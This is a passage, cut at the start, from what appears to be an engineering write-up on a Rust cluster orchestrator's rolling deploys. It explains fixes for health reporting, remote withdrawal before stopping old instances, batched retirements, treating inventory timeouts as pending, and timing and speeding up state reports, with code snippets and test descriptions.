        instance.state,
        ContainerState::Starting | ContainerState::HealthWait
    ) {
        return instance.state;
    }
    let service = ServiceId::new(&instance.namespace, &instance.app_name);
    let published = self.service_map.resolve(&service).is_some_and(|entry| {
        entry
            .backends
            .iter()
            .any(|backend| backend.instance_id == instance.id.0 && backend.healthy)
    });
    if published { ContainerState::Running } else { instance.state }
}
```

Only an instance that's still starting can be promoted, and only when the node's own service map routes to it as a healthy backend. Nothing else puts a starting instance there: a fresh instance's backend is unhealthy until its state reaches `Running`, so the test singles out exactly the rollout's published replacements. `resolve` returns an `Option<&ServiceEntry>`, and `is_some_and` runs the closure on the entry if there is one and answers `false` if there isn't, the way Python's `entry is not None and any(...)` would. Note that `reported_state` returns a `ContainerState` by value: it's a fieldless enum that derives `Copy`, so handing one back costs no more than returning an integer, and no borrow of the supervisor escapes.

The worker publishes the replacement before it begins the old instance's retirement, so no report can show the old one stopping without the new one healthy beside it. The catalogue goes from "old healthy" (perhaps via "both healthy") to "new healthy, old unhealthy", and every node's view flips in one step.

Nothing on the wire changed. The report has always carried a health status per instance, and the leader reads it the same way. Only what a node puts in it did, so `CURRENT` in `src/compatibility.rs` stays where it was.

### Tests

`a_published_rolling_replacement_reports_running_before_the_old_instance_retires` in the agent tests walks the loop through what the deploy worker asks of it, reserve, prepare, `Starting`, publish, begin retiring the old one, and reads the report snapshot at two points. Before publication the replacement reports `Starting`, because nothing routes to it yet. After publication and the start of the retirement it must report `Running` beside the old one's `Stopping`. Before the fix it reported `Starting` there.

`one_replica_rollout_keeps_a_healthy_backend_on_every_node` in `tests/cluster_failover.rs` (`make test-cluster`) is the demo in miniature. Three real nodes run a one-replica `cheese`, the test writes v2, and every 50 ms it reads each node's installed view of the service until every node routes only to the replacement. Every sample must have a healthy backend. The first draft of the test passed on the unfixed code, which was the interesting part. In the test cluster, reports go out every second, and a `script` app that dies on `SIGTERM` let the whole rollout finish between two reports, so no report ever caught the bad moment. The demo's real containers took seconds to stop, and the default report interval is five. So the test's app ignores `SIGTERM` and the spec sets `drain_timeout = "3s"`, which holds the old instance in `Stopping` for longer than a report interval, as a server finishing its requests would. Then it failed: two to three seconds in which both remote nodes listed two backends, neither healthy. With the fix, those same samples list the replacement healthy and the old one unhealthy.

### Stopping only once nobody routes to it

The report fix closes the `EPERM` gap. It didn't make a rollout seamless for other nodes, and the issue that came out of it (#1355) said why. Once the old instance's retirement began, the deploy worker drained it and stopped it. The drain waits for in-flight requests, but only the ones that came through this node's ingress proxy. A service-to-service caller on another node doesn't go through that proxy: its connect hook rewrites the virtual IP straight to the backend's address. So a server that exits the moment it gets `SIGTERM` could stop while another node, which hadn't polled the new catalogue yet, still routed to it. That caller got `ECONNREFUSED` instead of `EPERM`. Two replicas had the same window for each instance they replaced.

The protocol that knows when every node has dropped a backend already existed. It's the producer release from Chapter 3: before a node reuses a retired instance's host port or runtime address, it asks the leader, the leader fences that runtime execution, takes it out of the catalogue, and answers "confirmed" only once every consumer has sent a withdrawal receipt for a view without it. Until then it answers `202 Accepted`. The release just ran at the wrong moment for this question, after the stop, because that's when addresses get freed.

Nothing in the leader cares whether the process behind a fenced execution is still running. So the fix asks the same question twice. `retire_old_instance` in the deploy worker now waits for two things at once before the stop signal:

```rust
tokio::join!(
    self.ops.await_remote_withdrawal(id),
    drain_instance(&self.drains, id, drain_timeout),
);
stop_runtime_instance(&self.grill, id, &stop, self.stop_confirmation_timeout).await
```

`tokio::join!` polls both futures on the same task and finishes when both have. It's Go's `sync.WaitGroup` over two goroutines without the goroutines: nothing is spawned, so nothing can outlive the function, and the borrows of `self` and `id` stay legal. The rollout costs the longer of the two waits, not their sum.

`await_remote_withdrawal` sends a new `DeployOp`, `AwaitRemoteWithdrawal`, to the agent loop every 500 ms, and the loop answers with `confirm_producer_release`, the same function the release after the stop calls. That function was already written for the loop's rules. It starts the leader request on its own task and waits for it only until the turn's deadline. A later ask collects the answer rather than sending another. So the waiting happens on the worker, between turns, never on the loop. The worker gives up after `PRODUCER_RELEASE_PATIENCE`, five seconds, the patience the release after the stop already had.

What happens to a node that never answers? It costs at most those five seconds, and then the old instance stops anyway. That's a deliberate trade: a partitioned node can't hold every rollout in the cluster hostage. The leader discharges such a node once its view lease runs out (`onion::lease`), and the address release after the stop still holds the host port until the leader confirms, so nothing gets reused while somebody might route to it. An unreachable leader, or a node whose discovery ownership is uncertain, gets the same treatment, with a line in the log. A single node, or a cluster without durable discovery, has nothing to ask, so it doesn't wait at all.

The early ask changes nothing on the wire. The request, the fence and the answer are the ones the release has always used, and asking twice is fine because fencing an execution that's already fenced is a no-op. The answer after the stop then comes straight back as "confirmed". `CURRENT` stays where it was.

`a_rolling_retirement_stops_the_old_instance_only_after_other_nodes_drop_it` in the agent tests pins the order. It rolls a one-replica app against a fake leader that answers `202` once and then confirms, and at each request it records whether the mock runtime had already been told to stop the old instance. Before the fix, the first request arrived after the stop. Now both arrive while the old instance is still running.

We'd have liked a cluster test here too, like the one above, but the in-process test cluster talks plain HTTP and runs without durable discovery, and the producer release refuses both on purpose, so the test cluster never runs a release at all. The release's own tests cover the leader's side. The agent test covers the order.

The review of 0.2.4 found what that patience costs at scale (#1440). Picture a node that's slow to confirm, or down and not yet discharged. Every retirement then waits the full five seconds, and the deploy worker retired one instance at a time. Scaling 100 replicas to none spent eight minutes waiting on one node. And every 500 ms ask went to the leader as a `RetireEndpointExecution` write: up to ten Raft entries per retiring instance, each one fsynced on a quorum, to say "nothing has changed".

The writes were the easy half. Fencing an execution that's already fenced changes nothing, and a test already proved it: the second write leaves the state byte for byte the same. So the leader now answers a repeat from what it has committed. `DesiredState::committed_producer_release` returns `Some(released)` when the execution's fence is already there, and `None` when only the write can answer. That's the first ask, or a node whose identity has been retired, which the write refuses:

```rust
pub fn committed_producer_release(
    &self,
    node_id: &str,
    execution: &crate::grill::RuntimeExecution,
) -> Option<bool> {
    if self.security_state.crl.retired_nodes.contains_key(node_id)
        || !self.producer_retirements.fences(node_id, execution)
    {
        return None;
    }
    // ...and None if the catalogue still names a fenced backend
    Some(self.producer_retirements.release_confirmed(
        node_id,
        execution,
        &self.endpoint_withdrawals,
    ))
}
```

`Option<bool>` reads oddly at first if you come from Go, where you'd return `(released bool, ok bool)`. It's the same thing, but the compiler won't let the handler use `released` without first saying what happens when there isn't one. The handler already does a linearizable read of the security state before it trusts the caller's certificate, and that read proves this node leads and has applied everything committed. So the state it reads next is current, and the answer is the one the write would have given. `a_fenced_retirement_reads_the_answer_its_write_would_give` checks that answer against the write's at every step. `a_repeated_producer_release_commits_no_new_log_entry`, in the integration suite, asks four times and reads openraft's `last_log_index` after each: the first ask commits the fence, the other three add nothing. On the old handler they added three entries. Nothing changed on the wire, so `CURRENT` stays put.

The waits needed a different fix. The leader can't tell a slow node from a dead one any sooner than its view lease does, so we can't skip the wait. What we can do is stop queueing them. A scale-down, the surplus a rollout leaves behind and the whole of blue in a blue-green swap are batches: every instance in them is leaving anyway. `retire_old_instances` retires a batch together, 16 at a time:

```rust
for chunk in ids.chunks(RETIREMENT_CONCURRENCY) {
    let retiring = chunk
        .iter()
        .map(|id| self.retire_old_instance(id, drain_timeout));
    outcomes.extend(futures_util::future::join_all(retiring).await);
}
```

`join_all` polls every future in the chunk on the deploy task, the way `tokio::join!` polls two, so a chunk costs its slowest retirement, not the sum. Our first version used a stream's `buffered(16)`, which keeps all 16 slots busy instead of waiting for a whole chunk. It didn't compile, with "implementation of `FnOnce` is not general enough", pointing at the `tokio::spawn` that starts the deploy task. `tokio::spawn` needs a future that's `Send`, and the compiler has to prove that for every lifetime of the borrowed `id`. With the closure stored inside a stream adapter it can't, a known limit of today's trait solver. Chunks lose a little overlap and keep the borrow checker happy. Now 100 replicas cost seven waits, not a hundred. Why 16 and not all of them? Each waiting retirement asks through the agent loop every 500 ms, and each stop drives the runtime.

A rolling step still retires one old instance at a time, on purpose: `max_unavailable` is what decides how many may be down at once, and the rollout already waits on it. Scale-down changed in one more way. One failure used to stop the loop, and the rest weren't touched. Now they've all been stopped by the time we see the failure, so the worker finishes the bookkeeping for every one that stopped, then reports the first failure (`a_failed_retirement_in_a_batch_leaves_the_others_retired`). `a_batch_of_retirements_waits_out_the_patience_once` retires six instances while the loop's side answers "pending" for ever. On the serial code it took 27 seconds of paused tokio time. Now it's one patience.

### "I don't know" isn't "no"

The 0.4.0 integration soak found one more way for a release to sink a rollout (#2710). It rolled a blue-green app back on a node that had booted two minutes earlier, after the harness cut power to the whole cluster. The green fleet came up healthy and took the traffic, and blue stopped. Then the finalisation, the one op that swaps the bookkeeping over, failed:

```text
rollout finalisation failed: cannot retire artifacts for default__soak-bluegreen-1:
producer runtime inventory timed out; started replacements retained for cleanup
```

The release after the stop has to prove which launch held the old instance's address, so `confirm_producer_release` reads the runtime's launch inventory first. On the loop that read ends with the turn's deadline (#418). Every finalise turn on that node had already spent its 500 ms on journal writes and a firewall sync, so the read timed out before the runtime got a chance to answer. The journal's own meter says so: "runtime inventory 1 ms" in a turn that took 500.

A timeout came back as `RetirementState`, the error for "this retirement can't go ahead". `finalise_rolling_deploy` deferred only `ProducerReleasePending` and `StillRunning`, so `?` failed the whole rollout. The orchestrator retried it, and a retry is a new deploy. The retained greens counted as instances to replace, so each attempt started another green fleet, retired the last one (taking traffic away from instances that served it; the ingress answered `502` 71 times meanwhile) and failed on the same timeout. When the run ended, the node held greens from three attempts, the newest still starting.

But a read that ran out of time doesn't tell you anything about the launch. It's "I don't know", not "no". So `confirm_producer_release` now asks for the read in a form that keeps the two apart:

```rust
pub(super) enum InventoryRead {
    Answered(Option<Vec<RuntimeLaunch>>),
    TimedOut,
}
```

and turns `TimedOut` into `ProducerReleasePending`, the same answer an unanswered leader gives. Every caller already knew what to do with that one. A rolling step asks again for up to five seconds and then defers. The pre-stop wait does the same and stops the instance anyway. Finalisation defers the retirement, and the rollout completes. The old instance stays stopped, withdrawn and owned, keeping its address, and the health tick's `drive_deferred_retirements` finishes the release in a later turn, one with time for the read.

Could we have matched on the error's text instead, `reason.contains("timed out")`? It would have worked until somebody reworded the message. A variant is something the compiler checks. That's the same reason `Option<bool>` beat a pair of booleans above: the type says which questions have answers.

What about an inventory that never answers? The rollout doesn't wait for it any more, so there's nothing for it to time out. The old instance stays a deferred retirement for as long as the runtime is wedged. That's an owned, stopped instance with its address held, which is exactly right: until something proves which launch held that address, reusing it is the bug the producer release exists to prevent.

The tests are in `src/bun/agent/tests/finalise_inventory.rs`. `a_rollout_completes_when_the_runtime_inventory_answers_late` rolls a one-replica app, rolling and blue-green, with an inventory slower than the loop's patience. The rollout completes with one replacement started, the old instance is deferred with its port held, a second tick that times out changes nothing, and the tick after the inventory answers releases the port. `a_rollout_completes_and_keeps_owning_the_old_instance_while_the_inventory_never_answers` keeps the inventory slow throughout and checks that the rollout finishes within a bound, that it started one replacement, and that a later rollout doesn't count the deferred instance among those to replace. `a_rollout_with_a_prompt_inventory_retires_the_old_instance_at_once` is the control: a prompt inventory retires the old instance in the finalisation, as before. Both slow-inventory tests failed on the old code with the soak's error.

## Where do the seconds go?

Change one environment variable, run `relish apply --wait`, and the new version is up in a tenth of a second. The command comes back several seconds later. On a cluster where every other step is fast, what's it waiting for?

For a person that's a sip of coffee. For an agent trying its fifth fix in a row it adds up. So before touching any timer we built a stopwatch ([#3373](https://github.com/reliaburger/reliaburger/issues/3373)): `scripts/release/edit_to_verdict.py` makes one edit after another and says which wait took the time.

The first version of the question was "how long does wait 4 take?", with a list of nine waits read out of the code. It doesn't work, because the waits overlap: news of a healthy replacement travels in a state report, a leader tick and a placement poll, and all three are waits of their own. Add up a list like that and you get more than the whole. So the script measures *stages* instead. A stage starts exactly where the last one ended, so the stages of an edit add up to its total by construction, and each stage says which waits it belongs to.

What marks the end of a stage? We didn't want to add tracing to the product just to time it, so the script watches what's already there: the rollout record, the app's status and the service's backends on each node, each polled every 20 ms, plus Bun's own log line for the grant. One boundary had no witness. Nothing told you when a node's state report reached the leader. The leader knew, because it stamps each report as it comes in, so `GET /v1/cluster/capacity` now gives the report's age:

```rust
#[serde(default, skip_serializing_if = "Option::is_none")]
pub report_age_ms: Option<u64>,
```

The stamp is a `tokio::time::Instant`, a point on a clock that only counts forwards and means nothing to another machine. That's why the field is a duration and not a time: "3 seconds ago" survives a trip over the network. Our first version gave the time left until the report counts as stale instead, because the leader already published that deadline. It worked, and it was the wrong field: to get an arrival out of it you had to know the cluster's `stale_report_timeout_secs`, and the script had the default of 30 s written into it. An answer that only makes sense next to a setting you have to look up isn't an answer.

Some boundaries stay hidden, and the first run on runc taught us which. The status says "starting" for a replacement until its whole deploy ends, so the moment its check passes can't be seen; we take the report that named it instead. It says "stopping" for the old instance just as long, but the process id disappears when the process does. And journald hands lines to a follower up to a quarter of a second late, which made the leader's grant look later than the work it had granted. There the script counts back from the rollout's end, by the journal's own stamps. Where two waits still share a stage, the table says "at most".

### Don't measure in step with the thing you measure

Our first loop made each edit the moment the last one finished. But an edit finishes just after a leader tick, so the next one always met the timers at the same point of their periods, and the numbers came out beautifully consistent and wrong. The script now pauses for a random time, up to ten seconds, before each edit. Ten is a multiple of all three periods on the path (5, 2 and 1 s), so an edit is as likely to meet each timer early as late.

Watching costs something too. A few edits in every run are made with the watchers off, and the record prints both, so you can see whether the stopwatch slowed the runner down.

Random pauses weren't enough, though. The leader's tick and the node's placement poll have the *same* period, so how far apart they fall is settled when Bun starts and hardly changes after that. Four boots of Bun on one node gave median edits of 17, 9, 9 and 10 seconds. Twenty edits on one boot are a sample of one, whatever the table says. The script can merge the runs of several clusters into one table, and that's the table to trust.

### Waits that don't subtract

The state report takes 5 s, the drop takes 2: so making the drop instant saves 2 s, right? On our first cluster it would have saved nothing. On runc the leader needs two reports from the node, one that names the new instance and one that says the step is finished, and in all 40 edits of that first run they arrived 5.00 s apart. The routing, the drop, the drain and the address release all happen between the two and finish early. They're passengers waiting for the same bus. On a slower boot they seem to have arrived just after the bus had gone, and the same few seconds cost a whole extra period. That's why each change to this path has to be measured whole, never worked out from a table.

### What did the other side prove?

Comparing with Kubernetes needs the same care. `kubectl rollout status` says the new pod is available. `relish apply --wait` says the old instance has stopped and every node routes to the new one. Those are different claims, and dividing one time by the other gives a number that means nothing. So on both, the script also asks the app's service from every node, all the time, and keeps the first answer with the new value and the last with the old. That's what a user of the service would notice, and it doesn't depend on anybody's idea of "done". The first try showed why it matters: on k3s the verdict came after 0.6 s, and the first new answer after 1.8.

### Two kinds of edit

Here's one we didn't expect. On the process runtime an app with a port stops before it starts, because two processes can't share a host port ([one port, one listener](#one-port-one-listener)). Its rollout never waits for a replacement to be routed before the old instance goes, never asks other nodes to drop the old one and never releases an address. Three of the nine waits only exist when the replacement starts first, which is what happens on runc. So a number from a loopback cluster on a laptop, which is how we'd been timing this, can't stand in for the default runtime.

The tests (`scripts/release/test_edit_timeline.py`) feed the arithmetic made-up timelines, one of each kind. They check that the stages add up to the whole, that a wait which can't happen prints `n/a` rather than a flattering zero, and that a boundary nobody saw joins the two stages around it, named as such, instead of being guessed. The numbers themselves are in the dated records in `docs/qualification/`.

## Say it when it happens

The stopwatch gave a clear answer. The longest wait of an edit was the node's state report: every five seconds, and an edit on runc waits for two of them. The first tells the leader the replacement is healthy. The second tells it the node has finished.

So why not send the report when there's something to say ([#3374](https://github.com/reliaburger/reliaburger/issues/3374))? It sounds like a one-line change, and the sending nearly is. What took the thinking is everything that had come to rely on reports arriving every five seconds, without ever saying so.

### A hint, with a timer behind it

The agent knows when something happened. The report worker, a separate task, does the sending. Between them sits a `tokio::sync::Notify`:

```rust
if self.report_news.end_turn(instances) {
    wake.notify_one();
}
```

`Notify` carries no data, only "wake up". If the worker is waiting, it wakes. If it's busy sending, the `Notify` remembers one wake-up, and only one, however often `notify_one` is called meanwhile. In Go you'd write a channel of capacity one and a `select` with an empty `default`; here it's a type. That's the coalescing we want, and it comes from what the message means. The worker never learns *what* changed. It asks the agent for the whole current state, as it always did, so twenty changes need one report and not twenty.

The timer stays, and it doesn't move when an early report goes out. That's the rule for every wake-up in this chapter: **the wake-up makes it fast, the timer makes it right**. Lose the wake-up, drop the early report on the network, forget to call `notify_one` in some corner of the agent, and the cost is five seconds. Without a timer behind it, each of those would be a node the leader has the wrong idea about for good.

A failed early report isn't retried either. The worker goes quiet until the timer's next report gets through. Retrying sounds more helpful, but the sender backs off after a failure, up to four seconds, and an eager retry just before a tick would have the tick's own attempt refused. Fast paths mustn't make the slow path slower.

### What counts as news?

Our first list had everything in it: an app starting, stopping, its capacity, its restarts. Then we asked of each one who's waiting for it. An instance that starts serving, yes: the leader routes to it, and the rollout waits for that. An instance in trouble, yes. A version the node has finished deploying, yes. An old instance stopping? The leader ordered that, and it gains nothing by hearing it sooner. So one edit wakes the worker twice, and the steps between ride along.

A capacity refusal ("I've no room for this") is the odd one out. Somebody *is* waiting for it. But a node forgets a refusal once the leader takes the placement away, so on a full cluster the leader tries one node after another, and the report interval is what paces it. We left that one on the timer.

### An app that flaps

An app whose health check passes and fails ten times a second has news twenty times a second. And what happens when a thousand nodes get news at once? `EarlyBudget` is a *token bucket*: a node may save up a few early reports, and earns new ones slowly. The size depends on the cluster. A node in a small one earns two a second. From 100 nodes up, each node earns less the more of them there are, so that the whole cluster never earns more than 200 a second, which is what the timers of 1,000 nodes send anyway.

You don't need a counter, or a task that refills it. One instant will do, the moment the bucket would be full again:

```rust
pub(super) fn spend(&mut self, now: Instant, nodes: usize, report_interval: Duration) {
    let from = self.full_at.map_or(now, |full_at| full_at.max(now));
    self.full_at = Some(from + period(nodes, report_interval));
}
```

Each report pushes that moment one period further away, and time brings it closer for free. A node that has run out doesn't drop its news: it waits for the next token or the timer, whichever is first. So the worst a flapping app can do to a deploy on its node is to make it as slow as it used to be.

### The rule that was counting ticks

Then the hard part. We went through every reader of the reports and asked what it takes from their *timing*. Most take nothing: they act on one report, and a tick could always have landed at any moment, so an early report only adds moments that were already possible.

One reader counts. A rollout step carried over from a superseded rollout ends only after two reports newer than the one the leader held when it first saw the step ([#3081](https://github.com/reliaburger/reliaburger/issues/3081)). The argument was that the second one must have been sent after the leader saw the step. It still holds, but it isn't enough, and the code never said so. The node may have asked for its placement just before the step was carried, and the answer, with the old version in it, may still be on its way. With a timer, the second report came five seconds after the first, and five seconds is plenty for that answer to land. With early reports, both can come within a tenth of a second, both honest, both saying "v1, healthy", and a moment later the node starts on v2 with no step to pay for it.

Nobody had written down that the rule needed the five seconds. Now the code asks for them: the second report must come nine tenths of a report interval after the first (not the full interval, because two ticks are never exactly five seconds apart).

Measured by which clock? By both machines' clocks, without ever comparing one with the other. The leader compares two receipts on its own monotonic clock. And it compares the two collection times in the reports with each other, both of them the node's. The receipts alone would be fooled by a report that got stuck on the way for five seconds. The collection times alone would be fooled by a node whose clock jumped.

### Would the model have caught it?

The rollout's property test hadn't caught #3081 at first, because in its model reports arrived instantly. It wouldn't have caught this one either: reports were late by then, but placement answers weren't. So the model got the missing delays. A report is now up to two rounds on its way, an answer up to five, and a node reports on its timer every five rounds and early whenever it likes.

The first attempt at that passed with the old rule, which was a surprise. The answers in it took three rounds at most, and the leader needs four to see a step and then count two reports, so the race we were after couldn't happen. A property test only checks the worlds its strategies can build! With slower answers, and half of them as slow as they get, the old counting rule has a node deploying outside its budget within a few hundred cases, and the new one doesn't.

Look for the clock in your own model when you test something distributed. If everything arrives at once in there, you've tested the easy half.

### And the leader looks up

A report that arrives early is no use if the leader reads it two seconds later. Its scheduling loop ticks every two seconds, and a rolling deploy waits for that tick three times: to grant the step, to route to the replacement, to finish the rollout. So the loop got a second way to start:

```rust
let capacity_request = tokio::select! {
    _ = shutdown.cancelled() => break,
    _ = tick.tick() => None,
    Some(request) = capacity_requests.recv() => Some(request),
    () = wake.woken() => None,
};
```

`select!` waits for several futures, takes the first to finish and **drops the others**. That last part deserves a moment. In Go, the cases you don't take in a `select` are channels, and nothing happens to them. In Rust they're half-run functions, and dropping one throws its local variables away. If `woken` had noticed some news, kept that in a local and then lost the race to the tick, the news would be gone. So it keeps what it knows in `self`, and there's a test that drops it half-way. The word to look for in a crate's documentation is *cancel safe*.

Here the tick rule is easier to break than it was on the node. A thousand nodes send two hundred reports a second, and a pass over a cluster that size is real work, so the leader can't look up for each one. It compares a report with the same node's last one, and only wakes if something new serves, has failed or has finished deploying. And what if there's always news? After each pass, the loop rests four times as long as the pass took before it lets another early one in. That bounds the cost to a fifth of the loop's time without anybody having to know how long a pass takes on a cluster we've never seen.

The other trap was the leader waking itself. Every pass may write to Raft: placements, endpoints, rollout steps. If a write counted as news, one deploy would keep the loop running for ever. So only a spec that somebody *else* commits counts.

We also nearly let a question swallow the answer. `relish` can ask the same loop for a forecast ("would this fit?"), and that runs a pass too, one that stops before it places anything. Our first version marked all news as handled whenever a pass began. A forecast that came in right behind a new spec would have put that spec back on the tick. No test caught it; reading the loop again from top to bottom did, and now there's a test.

Our tests for all this were green while the thing didn't work. They wrote an app spec straight to the council and watched the leader wake. But `relish apply` never writes a bare spec. It wraps it in a *fence*, an entry that says "apply this only if the policies are still the ones I checked", and GitOps and `relish scale` have wrappers of their own. The list of what wakes the leader named the spec and not the wrappers, so a real apply still waited for the tick. A reviewer saw it. The lesson isn't about fences: a test that enters below the door your users come in by can't tell you whether the door opens. The test of the whole loop goes through the API now.

### What's left

Being quick also took away some luck we didn't know we had. One of our tests applied an app with three replicas as soon as a leader was elected, before the other two nodes had joined. The old tick was usually slow enough to let them in. The new leader wasn't: it put all three replicas on the only node it knew, itself. It can't wait for machines nobody has told it about, so our first thought was to make the test wait and put a warning in the manual. Then we counted. With the early wake, the test put everything on one node in most of its runs; on the tick alone, in none. Two seconds of luck turned out to be worth keeping. So for ten seconds after an election a new spec waits for the tick again, while a report still wakes the leader at once, because a failover needs that. The review found a hole in that as well: the loop learns that it leads from its own pass, up to two seconds late, and a spec arriving in between woke the very pass that noticed. So `specs_from` is an `Option<Instant>`, and `None` means "not known to lead: wait for the tick". The warning stays in the manual, since the tick is only luck. What mustn't happen is the same thing after an election in a cluster that's been running for months. There the new leader knows its nodes from gossip and holds off until they've reported, woken early or not, and `a_new_leader_places_nothing_early_while_a_node_it_knows_has_not_reported` keeps it that way.

An edit still doesn't get faster by everything those waits used to cost, because they overlap. Get the report there early and have the leader act on it at once, and the edit waits for the node's next placement poll, which comes every two seconds too. The leader's tick and that poll had been running in step, so for a part of each edit we've only swapped one wait for the other. That poll is what an edit waits for most now.

The stopwatch had something to learn too. It credits a stage to the last report before the leader acts. When the timer's own report happens to land just before a tick, that hides the early one that came well before it. So for the report's own delay we went back to the raw samples. Change what a tool measures, and it's worth checking that the tool still measures it.
